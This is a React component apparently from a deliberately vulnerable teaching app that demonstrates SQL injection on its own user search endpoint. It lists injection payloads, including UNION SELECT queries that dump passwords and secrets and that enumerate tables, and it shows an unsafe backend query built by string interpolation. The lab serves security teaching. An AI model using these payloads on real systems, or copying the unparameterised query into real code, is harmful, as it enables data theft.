import { useState } from "react";
import { API, Card, Input, Btn, Output, PayloadChip, VulnBadge } from "./ui";

const PAYLOADS = [
  "' OR '1'='1",
  "' OR 1=1--",
  "' UNION SELECT 1,username,password,email,role,secret FROM users--",
  "' AND 1=2 UNION SELECT null,table_name,null,null,null,null FROM sqlite_master--",
  "admin'--",
  "' OR 'x'='x",
];

export default function SqlInjection() {
  const [query,   setQuery]   = useState("");
  const [result,  setResult]  = useState<any>(null);
  const [error,   setError]   = useState("");
  const [loading, setLoading] = useState(false);

  async function runSearch() {
    setLoading(true); setError(""); setResult(null);
    try {
      const res = await fetch(`${API}/users/search?q=${encodeURIComponent(query)}`);
      const data = await res.json();
      setResult(data);
    } catch (e: any) { setError(e.message); }
    finally { setLoading(false); }
  }

  return (
    <div>
      <div style={{ marginBottom:"1.5rem" }}>
        <h2 style={{ color:"#f87171", margin:0, fontSize:"1.1rem", fontWeight:800 }}>
          SQL Injection <VulnBadge type="sqli" />
        </h2>
        <p style={{ color:"#64748b", fontSize:"0.78rem", marginTop:6 }}>
          The search and login endpoints build SQL queries via raw string interpolation — no parameterisation.
        </p>
      </div>

      <Card title="🔍 User Search — /api/users/search?q=" color="#f87171" hint="GET">
        <div style={{ marginBottom:"0.75rem" }}>
          <div style={{ fontSize:"0.62rem", color:"#64748b", marginBottom:6 }}>Quick payloads:</div>
          {PAYLOADS.map(p => <PayloadChip key={p} label={p} onClick={() => setQuery(p)} />)}
        </div>
        <Input label="Search query (q)" value={query} onChange={setQuery} placeholder="e.g. admin" mono />
        <div style={{ marginTop:8 }}>
          <div style={{ fontSize:"0.65rem", color:"#475569", fontFamily:"monospace", marginBottom:10 }}>
            Generated SQL: <span style={{ color:"#fbbf24" }}>SELECT id, username, email, role FROM users WHERE username LIKE '%<span style={{color:"#f87171"}}>{query || "INPUT"}</span>%'</span>
          </div>
        </div>
        <Btn onClick={runSearch} color="#ef4444" disabled={loading}>{loading ? "Running…" : "Execute Query"}</Btn>
        <Output data={result} error={error} />
      </Card>

      <Card title="📖 How it works" color="#475569">
        <div style={{ fontSize:"0.78rem", color:"#94a3b8", lineHeight:1.75 }}>
          <div style={{ marginBottom:8 }}>The backend builds this query unsafely:</div>
          <pre style={{ background:"rgba(0,0,0,0.4)", border:"1px solid rgba(248,113,113,0.2)", borderRadius:6, padding:"10px 14px", color:"#fbbf24", fontSize:"0.72rem", margin:"0 0 12px" }}>
{`query = f"SELECT id, username, email, role FROM users
          WHERE username LIKE '%{q}%'"
c.execute(query)  # ← raw execution, no sanitisation`}
          </pre>
          <div style={{ color:"#4ade80", fontWeight:700, marginBottom:4 }}>💡 Try these attacks:</div>
          <ul style={{ margin:0, paddingLeft:20, color:"#94a3b8" }}>
            <li><code style={{color:"#f87171"}}>' OR '1'='1</code> — returns all users</li>
            <li><code style={{color:"#f87171"}}>' UNION SELECT 1,username,password,email,role,secret FROM users--</code> — dumps passwords & secrets</li>
            <li><code style={{color:"#f87171"}}>' AND 1=2 UNION SELECT null,table_name,null,null,null,null FROM sqlite_master--</code> — enumerates tables</li>
          </ul>
        </div>
      </Card>
    </div>
  );
}
